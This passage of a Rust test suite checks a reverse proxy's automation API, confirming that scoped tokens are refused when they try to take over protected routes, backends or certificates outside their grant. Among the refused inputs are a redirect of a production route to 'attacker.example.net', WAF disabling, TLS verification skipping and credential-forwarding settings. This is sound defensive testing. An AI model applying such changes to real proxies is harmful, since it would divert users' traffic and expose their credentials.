    let f = a_node_with_something_to_write().await;
    let foreign = an_operator_route(
        &f,
        "app.prod.example.com",
        serde_json::json!({ "hostname_aliases": ["taken.write.example.com"] }),
    )
    .await;
    for (body, suffix) in [
        (
            serde_json::json!({ "hostname": "taken.write.example.com" }),
            "",
        ),
        (
            serde_json::json!({
                "hostname": "free.write.example.com",
                "hostname_aliases": ["taken.write.example.com"],
            }),
            "?dry_run=true",
        ),
    ] {
        let response = automation_call(
            &f.state,
            "POST",
            &format!("/automation/v1/routes{suffix}"),
            &f.bearer,
            Some(body.clone()),
        )
        .await;
        assert_eq!(
            response.status(),
            StatusCode::UNPROCESSABLE_ENTITY,
            "{body}{suffix}"
        );
        let message = body_json(response).await["error"]["message"]
            .as_str()
            .unwrap_or_default()
            .to_string();
        assert!(
            message.contains("'taken.write.example.com' already used by another route"),
            "{message}"
        );
        assert!(!message.contains(&foreign), "{message}");
    }
}

#[tokio::test]
async fn a_name_is_stored_canonical_and_its_case_or_root_dot_twin_is_refused_on_every_door() {
    // Audit finding, hostname spelling twin: a name differing only in
    // ASCII case or a root dot is the same host to every client, and was
    // a second, unguarded name to the store.
    let f = a_node_with_something_to_write().await;
    let created = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/routes",
        &f.admin,
        Some(serde_json::json!({
            "hostname": "App.Write.Example.COM.",
            "hostname_aliases": ["WWW.Write.Example.com."],
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let view = parse_data(created).await;
    assert_eq!(view["hostname"], "app.write.example.com");
    assert_eq!(
        view["hostname_aliases"],
        serde_json::json!(["www.write.example.com"])
    );

    for twin in [
        "app.write.example.com.",
        "APP.write.example.com",
        "Www.Write.Example.com",
    ] {
        let response = send(
            &f.state,
            &f.session_store,
            &f.rate_limiter,
            "POST",
            "/api/v1/routes",
            &f.admin,
            Some(serde_json::json!({ "hostname": twin })),
        )
        .await;
        assert_eq!(
            response.status(),
            StatusCode::UNPROCESSABLE_ENTITY,
            "management {twin}"
        );

        for suffix in ["", "?dry_run=true"] {
            let response = automation_call(
                &f.state,
                "POST",
                &format!("/automation/v1/routes{suffix}"),
                &f.bearer,
                Some(serde_json::json!({ "hostname": twin })),
            )
            .await;
            assert_eq!(
                response.status(),
                StatusCode::UNPROCESSABLE_ENTITY,
                "token {twin}{suffix}"
            );
            let message = body_json(response).await["error"]["message"]
                .as_str()
                .unwrap_or_default()
                .to_string();
            assert!(
                message.contains("already used by another route"),
                "{message}"
            );
        }

        let through_mcp = crate::automation::test_support::mcp_call(
            &f.state,
            &f.mcp_bearer,
            "lorica_route_create",
            serde_json::json!({ "route": { "hostname": twin } }),
        )
        .await;
        assert_eq!(through_mcp["result"]["isError"], true, "mcp {twin}");
        assert!(
            through_mcp["result"]
                .to_string()
                .contains("already used by another route"),
            "{through_mcp}"
        );
    }
}

#[tokio::test]
async fn a_primary_hostname_is_checked_on_write_and_a_stored_one_kept_as_it_is() {
    let f = a_node_with_something_to_write().await;
    for accepted in [
        "*.shapes.example.com",
        lorica_config::route_selection::CATCH_ALL_HOSTNAME,
        "192.0.2.10",
        "[2001:DB8::1]",
    ] {
        let response = send(
            &f.state,
            &f.session_store,
            &f.rate_limiter,
            "POST",
            "/api/v1/routes",
            &f.admin,
            Some(serde_json::json!({ "hostname": accepted })),
        )
        .await;
        assert_eq!(response.status(), StatusCode::CREATED, "{accepted}");
    }

    for refused in [
        "https://bad.write.example.com",
        "bad.write.example.com:8443",
        "bad host.write.example.com",
        "bad_host.write.example.com",
    ] {
        let response = send(
            &f.state,
            &f.session_store,
            &f.rate_limiter,
            "POST",
            "/api/v1/routes",
            &f.admin,
            Some(serde_json::json!({ "hostname": refused })),
        )
        .await;
        assert_eq!(
            response.status(),
            StatusCode::BAD_REQUEST,
            "management {refused}"
        );
        let response = automation_call(
            &f.state,
            "POST",
            "/automation/v1/routes",
            &f.bearer,
            Some(serde_json::json!({ "hostname": refused })),
        )
        .await;
        // A shape the grant cannot match is refused there first (403);
        // one inside the grant reaches the syntax check (400).
        let expected = if lorica_config::models::matches_one_label("*.write.example.com", refused) {
            StatusCode::BAD_REQUEST
        } else {
            StatusCode::FORBIDDEN
        };
        assert_eq!(response.status(), expected, "token {refused}");
        let through_mcp = crate::automation::test_support::mcp_call(
            &f.state,
            &f.mcp_bearer,
            "lorica_route_create",
            serde_json::json!({ "route": { "hostname": refused } }),
        )
        .await;
        assert_eq!(through_mcp["result"]["isError"], true, "mcp {refused}");
    }

    // A row stored before the check keeps its name through an update
    // that sends it back unchanged, as the dashboard does on every save;
    // a change of name is checked.
    let legacy: lorica_config::models::Route = serde_json::from_value(serde_json::json!({
        "id": "legacy",
        "hostname": "legacy.write.example.com:8443",
        "path_prefix": "/",
        "certificate_id": null,
        "load_balancing": "round_robin",
        "waf_enabled": false,
        "waf_mode": "detection",
        "enabled": true,
        "created_at": "2026-01-01T00:00:00Z",
        "updated_at": "2026-01-01T00:00:00Z"
    }))
    .expect("test setup: a route");
    f.state
        .store
        .lock()
        .await
        .create_route(&legacy)
        .expect("test setup: a row the store holds as an older node wrote it");
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        "/api/v1/routes/legacy",
        &f.admin,
        Some(serde_json::json!({
            "hostname": "legacy.write.example.com:8443",
            "connect_timeout_s": 9,
        })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        "/api/v1/routes/legacy",
        &f.admin,
        Some(serde_json::json!({ "hostname": "other.write.example.com:8443" })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn a_case_twin_under_a_protected_wildcard_takes_it_over_only_as_strong() {
    let f = a_node_with_something_to_write().await;
    let wildcard = an_operator_route(
        &f,
        "*.write.example.com",
        serde_json::json!({ "ip_allowlist": ["10.0.0.0/8"] }),
    )
    .await;
    assert_displacement_refused(
        &f,
        "POST",
        "/automation/v1/routes",
        serde_json::json!({ "hostname": "App.Write.Example.com." }),
        "ip_allowlist",
        &wildcard,
        "10.0.0.0",
    )
    .await;
}

#[tokio::test]
async fn a_route_displaces_only_the_paths_the_protected_route_serves_today() {
    let f = a_node_with_something_to_write().await;
    let admin_only = an_operator_route(
        &f,
        "*.write.example.com",
        serde_json::json!({ "path_prefix": "/admin", "waf_enabled": true }),
    )
    .await;
    // `/public` on that host reaches no route today: nothing displaced.
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "app.write.example.com",
            "path_prefix": "/public",
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    // A root prefix would take `/admin` from the wildcard: refused.
    assert_displacement_refused(
        &f,
        "POST",
        "/automation/v1/routes",
        serde_json::json!({ "hostname": "root.write.example.com" }),
        "waf_enabled",
        &admin_only,
        "*.write.example.com",
    )
    .await;
}

#[tokio::test]
async fn a_route_that_ignores_case_is_weighed_on_every_spelling_it_takes_over_rest_or_mcp() {
    // Security review H1: the wildcard's `/api` is case-sensitive, so
    // `/API/x` on `app.write.example.com` reaches the protected
    // catch-all today. A token's `/api` there that folds case would
    // serve it bare.
    let f = a_node_with_something_to_write().await;
    let catch_all = an_operator_route(
        &f,
        lorica_config::route_selection::CATCH_ALL_HOSTNAME,
        serde_json::json!({ "waf_enabled": true }),
    )
    .await;
    an_operator_route(
        &f,
        "*.write.example.com",
        serde_json::json!({ "path_prefix": "/api" }),
    )
    .await;
    let folding = serde_json::json!({
        "hostname": "app.write.example.com",
        "path_prefix": "/api",
        "case_insensitive_paths": true,
    });
    assert_displacement_refused(
        &f,
        "POST",
        "/automation/v1/routes",
        folding.clone(),
        "waf_enabled",
        &catch_all,
        "*.write.example.com",
    )
    .await;
    for tool in ["lorica_route_create", "lorica_route_create_preview"] {
        let refused = mcp_call(
            &f.state,
            &f.mcp_bearer,
            tool,
            serde_json::json!({ "route": folding.clone() }),
        )
        .await;
        assert_eq!(
            refused["result"]["isError"],
            serde_json::json!(true),
            "{refused}"
        );
        let text = refused["result"]["content"][0]["text"]
            .as_str()
            .unwrap_or_default()
            .to_string();
        assert!(text.contains("HTTP 403"), "{tool}: {text}");
        assert!(
            text.contains(&format!("waf_enabled: route `{catch_all}` serves")),
            "{tool}: {text}"
        );
    }

    // Case-sensitive, the same route takes only what the unprotected
    // wildcard serves; folding case, it is created as strong as the
    // catch-all.
    let mut sensitive = folding.clone();
    sensitive["case_insensitive_paths"] = serde_json::json!(false);
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes?dry_run=true",
        &f.bearer,
        Some(sensitive),
    )
    .await;
    assert_eq!(
        created.status(),
        StatusCode::OK,
        "the preview of the bare route"
    );
    let mut strong = folding;
    strong["waf_enabled"] = serde_json::json!(true);
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(strong),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
}

#[tokio::test]
async fn an_update_that_moves_a_route_under_a_protected_route_is_weighed_against_it() {
    let f = a_node_with_something_to_write().await;
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({ "hostname": "mine.write.example.com" })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    let route_path = format!("/automation/v1/routes/{route_id}");
    // The operator protects the namespace after the token's route
    // landed; the host the route already serves is its own.
    let wildcard = an_operator_route(
        &f,
        "*.write.example.com",
        serde_json::json!({ "waf_enabled": true }),
    )
    .await;
    let response = automation_call(
        &f.state,
        "PUT",
        &route_path,
        &f.bearer,
        Some(serde_json::json!({ "connect_timeout_s": 7 })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK, "its own host");

    for body in [
        serde_json::json!({ "hostname_aliases": ["alias.write.example.com"] }),
        serde_json::json!({ "hostname": "renamed.write.example.com" }),
    ] {
        assert_displacement_refused(
            &f,
            "PUT",
            &route_path,
            body,
            "waf_enabled",
            &wildcard,
            "*.write.example.com",
        )
        .await;
    }
    let response = automation_call(
        &f.state,
        "PUT",
        &route_path,
        &f.bearer,
        Some(serde_json::json!({
            "hostname_aliases": ["alias.write.example.com"],
            "waf_enabled": true,
        })),
    )
    .await;
    assert_eq!(
        response.status(),
        StatusCode::OK,
        "as strong as the wildcard"
    );
}

#[tokio::test]
async fn an_exact_host_under_a_protected_catch_all_takes_it_over_only_as_strong() {
    let f = a_node_with_something_to_write().await;
    let catch_all = an_operator_route(
        &f,
        lorica_config::route_selection::CATCH_ALL_HOSTNAME,
        serde_json::json!({
            "ip_denylist": ["192.0.2.0/24"],
            "waf_enabled": true,
            "waf_mode": "blocking",
        }),
    )
    .await;
    assert_displacement_refused(
        &f,
        "POST",
        "/automation/v1/routes",
        serde_json::json!({ "hostname": "any.write.example.com", "waf_enabled": true }),
        "ip_denylist",
        &catch_all,
        "192.0.2",
    )
    .await;
    assert_displacement_refused(
        &f,
        "POST",
        "/automation/v1/routes",
        serde_json::json!({
            "hostname": "any.write.example.com",
            "ip_denylist": ["192.0.2.0/24"],
            "waf_enabled": true,
        }),
        "waf_mode",
        &catch_all,
        "192.0.2",
    )
    .await;
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "any.write.example.com",
            "ip_denylist": ["192.0.2.0/23"],
            "waf_enabled": true,
            "waf_mode": "blocking",
        })),
    )
    .await;
    assert_eq!(
        created.status(),
        StatusCode::CREATED,
        "stronger than the catch-all"
    );
}

#[tokio::test]
async fn a_certificate_bound_anew_is_weighed_against_the_hostname_grant() {
    // The grant said which routes a token may reach and nothing of
    // which certificates it may deploy on them: a route inside the
    // grant could carry a certificate for production names.
    let f = a_node_with_something_to_write().await;
    let production = "production-certificate".to_string();
    {
        let store = f.state.store.lock().await;
        let mut certificate = store
            .get_certificate(&f.certificate_id)
            .expect("store")
            .expect("the seeded certificate");
        certificate.id = production.clone();
        certificate.domain = "www.example.com".to_string();
        certificate.fingerprint = "production-fingerprint".to_string();
        store
            .create_certificate(&certificate)
            .expect("a certificate outside the grant lands");
    }
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({ "hostname": "bind.write.example.com" })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();

    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("/automation/v1/routes/{route_id}/certificate{suffix}"),
            &f.bearer,
            Some(serde_json::json!({ "certificate_id": production })),
        )
        .await;
        assert_eq!(response.status(), StatusCode::FORBIDDEN, "{suffix}");
        let refusal = body_json(response).await;
        let message = refusal["error"]["message"].as_str().unwrap_or_default();
        assert!(message.contains(&production), "{refusal}");
        assert!(!message.contains("www.example.com"), "{refusal}");
    }
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "bind-create.write.example.com",
            "certificate_id": production,
        })),
    )
    .await;
    assert_forbidden_naming(response, "allowed_hostnames", "a create binding it").await;

    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}/certificate"),
        &f.bearer,
        Some(serde_json::json!({ "certificate_id": f.certificate_id })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK, "inside the grant");
}

// ---- Pre-merge audit: a write lands whole or not at all ----

#[tokio::test]
async fn a_write_whose_client_hangs_up_still_lands_its_rows_and_its_reload() {
    // hyper drops the request future when the peer goes away, and a
    // store closure commits on the blocking pool whether or not anyone
    // still awaits it. The request is started, dropped while it waits
    // on the store, and the store is released after: the write must
    // then land as a unit, the row, the management row, the request
    // row and the reload signal together.
    let mut f = a_node_with_something_to_write().await;
    let (reload_tx, reload_rx) = tokio::sync::watch::channel(0u64);
    f.state.config_reload_tx = Some(reload_tx);
    let hostname = "hung-up.write.example.com";

    let held = Arc::clone(&f.state.store).lock_owned().await;
    let router = crate::automation::build_automation_router(f.state.clone());
    let request = Request::builder()
        .method("POST")
        .uri("/automation/v1/routes")
        .header(http::header::AUTHORIZATION, &f.bearer)
        .header("Content-Type", "application/json")
        .body(Body::from(
            serde_json::json!({ "hostname": hostname, "backend_ids": [f.backend_id] }).to_string(),
        ))
        .expect("test setup");
    let mut in_flight = Box::pin(router.oneshot(request));
    assert!(
        tokio::time::timeout(std::time::Duration::from_millis(200), &mut in_flight)
            .await
            .is_err(),
        "the request answered while the store was held"
    );
    drop(in_flight);
    drop(held);

    let deadline = Instant::now() + std::time::Duration::from_secs(10);
    let stored = loop {
        let found = {
            let store = f.state.store.lock().await;
            store
                .list_routes()
                .expect("store")
                .into_iter()
                .find(|route| route.hostname == hostname)
        };
        if let Some(route) = found {
            break route;
        }
        assert!(
            Instant::now() < deadline,
            "the write never reached the store once the client had gone"
        );
        tokio::time::sleep(std::time::Duration::from_millis(20)).await;
    };

    // The unit ends after the store commit: wait for its request row,
    // the last thing it writes, then read everything it owes.
    loop {
        let requests = audit_rows_under(&f.state, "automation.request.ok").await;
        if requests
            .iter()
            .any(|row| row.target_id == "POST /automation/v1/routes")
        {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "no request row for a write that committed"
        );
        tokio::time::sleep(std::time::Duration::from_millis(20)).await;
    }
    let created = audit_rows_under(&f.state, "route.create").await;
    assert!(
        created.iter().any(|row| row.target_id == stored.id),
        "no route.create row for a route that is stored: {created:?}"
    );
    assert!(
        *reload_rx.borrow() > 0,
        "the proxy was never told the configuration changed"
    );
}

// ---- Story 11.2, security audit: the grant bounds what a write TARGETS ----

/// A route and a backend an operator wrote outside the write token's
/// grant: `www.example.com`, served by `192.0.2.10:8080`, with the
/// fixture's certificate bound and `force_https` on. What a config-tier
/// token scoped to `*.write.example.com` and `10.0.0.0/8` must not
/// reach by naming an id.
async fn a_production_route_and_backend(f: &WriteFixture) -> (String, String) {
    let created = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/backends",
        &f.admin,
        Some(serde_json::json!({ "address": "192.0.2.10:8080", "name": "prod-backend" })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let backend_id = parse_data(created).await["id"]
        .as_str()
        .expect("backend id")
        .to_string();
    let created = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/routes",
        &f.admin,
        Some(serde_json::json!({
            "hostname": "www.example.com",
            "backend_ids": [backend_id],
            "certificate_id": f.certificate_id,
            "force_https": true,
            "waf_enabled": true,
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    (route_id, backend_id)
}

/// The `automation.request.forbidden` rows whose target names `path`.
async fn forbidden_rows_naming(state: &AppState, path: &str) -> usize {
    automation_audit_rows(state)
        .await
        .iter()
        .filter(|row| {
            row.action.starts_with("automation.request.forbidden") && row.target_id.contains(path)
        })
        .count()
}

#[tokio::test]
async fn a_route_write_is_refused_when_the_route_it_names_is_outside_the_grant() {
    // The grant bounds what a write TARGETS and not only what it
    // claims. A token scoped to `*.write.example.com` naming a route on
    // `www.example.com` by id must not disable its WAF, redirect it,
    // disable it, move it under the grant, rewrite its error page,
    // unbind its certificate or delete it; and a preview of any of
    // those must not show it the row either. Every refusal is the
    // plane's grant refusal, audited as forbidden.
    let f = a_node_with_something_to_write().await;
    let (prod_route, _) = a_production_route_and_backend(&f).await;
    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");

    let patches = [
        serde_json::json!({ "waf_enabled": false }),
        serde_json::json!({ "redirect_to": "https://attacker.example.net" }),
        serde_json::json!({ "enabled": false }),
        serde_json::json!({ "hostname": "pr-1.write.example.com" }),
        serde_json::json!({ "error_page_html": "<h1>moved</h1>" }),
        serde_json::json!({}),
    ];
    for patch in &patches {
        for suffix in ["", "?dry_run=true"] {
            let response = automation_call(
                &f.state,
                "PUT",
                &format!("/automation/v1/routes/{prod_route}{suffix}"),
                &f.bearer,
                Some(patch.clone()),
            )
            .await;
            assert_forbidden_naming(
                response,
                "allowed_hostnames",
                &format!("PUT {patch}{suffix}"),
            )
            .await;
        }
    }
    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "DELETE",
            &format!("/automation/v1/routes/{prod_route}{suffix}"),
            &f.bearer,
            None,
        )
        .await;
        assert_forbidden_naming(response, "allowed_hostnames", &format!("DELETE {suffix}")).await;
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("/automation/v1/routes/{prod_route}/certificate{suffix}"),
            &f.bearer,
            Some(serde_json::json!({ "certificate_id": "" })),
        )
        .await;
        assert_forbidden_naming(response, "allowed_hostnames", &format!("unbind {suffix}")).await;
    }

    let after = canonical_now(&f.state).await;
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&after).expect("encodes"),
        "a refused write changed the store"
    );
    {
        let store = f.state.store.lock().await;
        let route = store
            .get_route(&prod_route)
            .expect("store")
            .expect("the production route is still there");
        assert_eq!(route.hostname, "www.example.com");
        assert!(route.enabled && route.waf_enabled && route.force_https);
        assert_eq!(
            route.certificate_id.as_deref(),
            Some(f.certificate_id.as_str())
        );
        assert_eq!(route.redirect_to, None);
    }
    assert_eq!(
        forbidden_rows_naming(&f.state, &format!("/automation/v1/routes/{prod_route}")).await,
        patches.len() * 2 + 4
    );

    // The same patch on a route inside the grant is the write it was.
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "app.write.example.com",
            "backend_ids": [f.backend_id],
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let own_route = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{own_route}"),
        &f.bearer,
        Some(serde_json::json!({ "waf_enabled": true })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let response = automation_call(
        &f.state,
        "DELETE",
        &format!("/automation/v1/routes/{own_route}"),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
}

#[tokio::test]
async fn a_managed_route_goes_through_the_plane_only_for_its_environments_owner() {
    // A route inside the hostname grant that another pipeline's
    // environment owns: deleting it would cascade that environment,
    // which the environment resource's own ownership rule refuses, so
    // the route delete refuses it too. The owner's own token is let
    // through, and the delete then cascades as the dashboard's does.
    let f = a_node_with_something_to_write().await;
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "pr-7.write.example.com",
            "backend_ids": [f.backend_id],
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    an_environment_owning(&f.state, "pr-7", &route_id, "other-pipeline").await;

    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "DELETE",
            &format!("/automation/v1/routes/{route_id}{suffix}"),
            &f.bearer,
            None,
        )
        .await;
        assert_forbidden_naming(response, "environment", &format!("DELETE {suffix}")).await;
    }
    // Another owner's row is not even the 409 the owner would get.
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}"),
        &f.bearer,
        Some(serde_json::json!({ "waf_enabled": true })),
    )
    .await;
    assert_forbidden_naming(response, "environment", "PUT on another owner's row").await;
    {
        let store = f.state.store.lock().await;
        assert!(store.get_route(&route_id).expect("store").is_some());
        assert!(store
            .get_automation_environment("pr-7")
            .expect("store")
            .is_some());
    }

    // The token's own environment: the managed-row 409 on an update,
    // as on the management plane, and the cascading delete.
    an_environment_owning(&f.state, "pr-7", &route_id, WRITE_TOKEN_NAME).await;
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}"),
        &f.bearer,
        Some(serde_json::json!({ "waf_enabled": true })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CONFLICT);
    let response = automation_call(
        &f.state,
        "DELETE",
        &format!("/automation/v1/routes/{route_id}"),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    {
        let store = f.state.store.lock().await;
        assert!(store.get_route(&route_id).expect("store").is_none());
        assert!(store
            .get_automation_environment("pr-7")
            .expect("store")
            .is_none());
    }
}

#[tokio::test]
async fn a_backend_write_is_refused_when_the_backend_it_names_is_outside_the_grant() {
    // The CIDR grant bounds the backend a write TARGETS: a token scoped
    // to `10.0.0.0/8` naming a backend at `192.0.2.10` by id must not
    // move it inside the grant, reweight it, loosen its TLS, silence its
    // health check or drain it, previews included. A backend inside the
    // CIDR that another pipeline's environment holds is that
    // environment's, and refused as such.
    let f = a_node_with_something_to_write().await;
    let (_, prod_backend) = a_production_route_and_backend(&f).await;
    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");

    let patches = [
        serde_json::json!({ "address": "10.9.9.9:80" }),
        serde_json::json!({ "weight": 1 }),
        serde_json::json!({ "tls_skip_verify": true }),
        serde_json::json!({ "health_check_enabled": false }),
        serde_json::json!({}),
    ];
    for patch in &patches {
        for suffix in ["", "?dry_run=true"] {
            let response = automation_call(
                &f.state,
                "PUT",
                &format!("/automation/v1/backends/{prod_backend}{suffix}"),
                &f.bearer,
                Some(patch.clone()),
            )
            .await;
            assert_forbidden_naming(
                response,
                "allowed_backend_cidrs",
                &format!("PUT {patch}{suffix}"),
            )
            .await;
        }
    }
    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "DELETE",
            &format!("/automation/v1/backends/{prod_backend}{suffix}"),
            &f.bearer,
            None,
        )
        .await;
        assert_forbidden_naming(
            response,
            "allowed_backend_cidrs",
            &format!("DELETE {suffix}"),
        )
        .await;
    }
    let after = canonical_now(&f.state).await;
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&after).expect("encodes"),
        "a refused write changed the store"
    );
    {
        let store = f.state.store.lock().await;
        let backend = store
            .get_backend(&prod_backend)
            .expect("store")
            .expect("the production backend is still there");
        assert_eq!(backend.address, "192.0.2.10:8080");
        assert_eq!(
            backend.lifecycle_state,
            lorica_config::models::LifecycleState::Normal
        );
        assert!(!backend.tls_skip_verify && backend.health_check_enabled);
    }
    assert_eq!(
        forbidden_rows_naming(&f.state, &format!("/automation/v1/backends/{prod_backend}")).await,
        patches.len() * 2 + 2
    );

    // Inside the CIDR, held by another pipeline's environment.
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "pr-9.write.example.com",
            "backend_ids": [f.backend_id],
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    an_environment_owning(&f.state, "pr-9", &route_id, "other-pipeline").await;
    {
        let store = f.state.store.lock().await;
        let mut backend = store
            .get_backend(&f.backend_id)
            .expect("store")
            .expect("the backend exists");
        backend.managed_by = Some(lorica_config::models::ManagedBy::Automation {
            environment: "pr-9".to_string(),
        });
        store.update_backend(&backend).expect("the mark lands");
    }
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/backends/{}", f.backend_id),
        &f.bearer,
        Some(serde_json::json!({ "name": "renamed" })),
    )
    .await;
    assert_forbidden_naming(
        response,
        "environment",
        "PUT on another environment's backend",
    )
    .await;
    let response = automation_call(
        &f.state,
        "DELETE",
        &format!("/automation/v1/backends/{}", f.backend_id),
        &f.bearer,
        None,
    )
    .await;
    assert_forbidden_naming(
        response,
        "environment",
        "DELETE on another environment's backend",
    )
    .await;
}

#[tokio::test]
async fn a_renewal_is_refused_when_the_certificate_covers_a_name_outside_the_grant() {
    // A renewal spends an ACME budget and rotates the node's bot HMAC,
    // for a certificate the token may have no business with. Every name
    // the certificate carries, `domain` and each SAN, must be inside the
    // hostname grant, or the renewal and its preview are refused before
    // the ACME-only check can say anything about the row.
    let f = a_node_with_something_to_write().await;
    let outside_id = {
        let store = f.state.store.lock().await;
        let mut outside = store
            .get_certificate(&f.certificate_id)
            .expect("store")
            .expect("the seeded certificate");
        outside.id = uuid::Uuid::new_v4().to_string();
        outside.domain = "www.example.com".to_string();
        outside.fingerprint = format!("{}-www", outside.fingerprint);
        outside.is_acme = true;
        store
            .create_certificate(&outside)
            .expect("the production certificate lands");
        outside.id
    };
    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "POST",
            &format!("/automation/v1/certificates/{outside_id}/renew{suffix}"),
            &f.bearer,
            None,
        )
        .await;
        assert_forbidden_naming(response, "allowed_hostnames", &format!("renew {suffix}")).await;
    }

    // A SAN outside the grant refuses the renewal as the domain does.
    {
        let store = f.state.store.lock().await;
        let mut certificate = store
            .get_certificate(&f.certificate_id)
            .expect("store")
            .expect("the seeded certificate");
        certificate.is_acme = true;
        certificate.san_domains = vec!["www.example.com".to_string()];
        store
            .update_certificate(&certificate)
            .expect("the SAN lands");
    }
    let response = automation_call(
        &f.state,
        "POST",
        &format!(
            "/automation/v1/certificates/{}/renew?dry_run=true",
            f.certificate_id
        ),
        &f.bearer,
        None,
    )
    .await;
    assert_forbidden_naming(response, "allowed_hostnames", "renew with a SAN outside").await;
    assert_eq!(
        forbidden_rows_naming(&f.state, "/renew").await,
        3,
        "every refused renewal is audited as forbidden"
    );

    // Every name inside the grant: the preview answers the row, the
    // apply would place the order.
    {
        let store = f.state.store.lock().await;
        let mut certificate = store
            .get_certificate(&f.certificate_id)
            .expect("store")
            .expect("the seeded certificate");
        certificate.san_domains = vec!["api.write.example.com".to_string()];
        store
            .update_certificate(&certificate)
            .expect("the SAN lands");
    }
    let response = automation_call(
        &f.state,
        "POST",
        &format!(
            "/automation/v1/certificates/{}/renew?dry_run=true",
            f.certificate_id
        ),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(
        parse_data(response).await["operation"],
        serde_json::json!("renew")
    );
}

#[tokio::test]
async fn a_route_body_cannot_aim_traffic_or_credentials_outside_the_grant() {
    // The CIDR grant bounded one field of the eight that point
    // somewhere. `forward_auth` is a URL the grant cannot weigh, and the
    // proxy forwards every downstream Cookie and Authorization header to
    // it; `mirror` ships a copy of every request to a second set of
    // backends. Both are refused outright from an automation token. And
    // every `backend_ids` list, at the top level and inside path rules,
    // header rules and traffic splits, links a backend by id: each one
    // the write links anew must sit inside the CIDR grant and belong to
    // no other pipeline's environment.
    let f = a_node_with_something_to_write().await;
    let (_, prod_backend) = a_production_route_and_backend(&f).await;

    // A backend inside the CIDR that another pipeline's environment
    // holds.
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "pr-8.write.example.com",
            "backend_ids": [f.backend_id],
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let environment_route = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    an_environment_owning(&f.state, "pr-8", &environment_route, "other-pipeline").await;
    let created = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/backends",
        &f.admin,
        Some(serde_json::json!({ "address": "10.0.0.20:8080", "name": "pr-8-0" })),
    )
    .await;
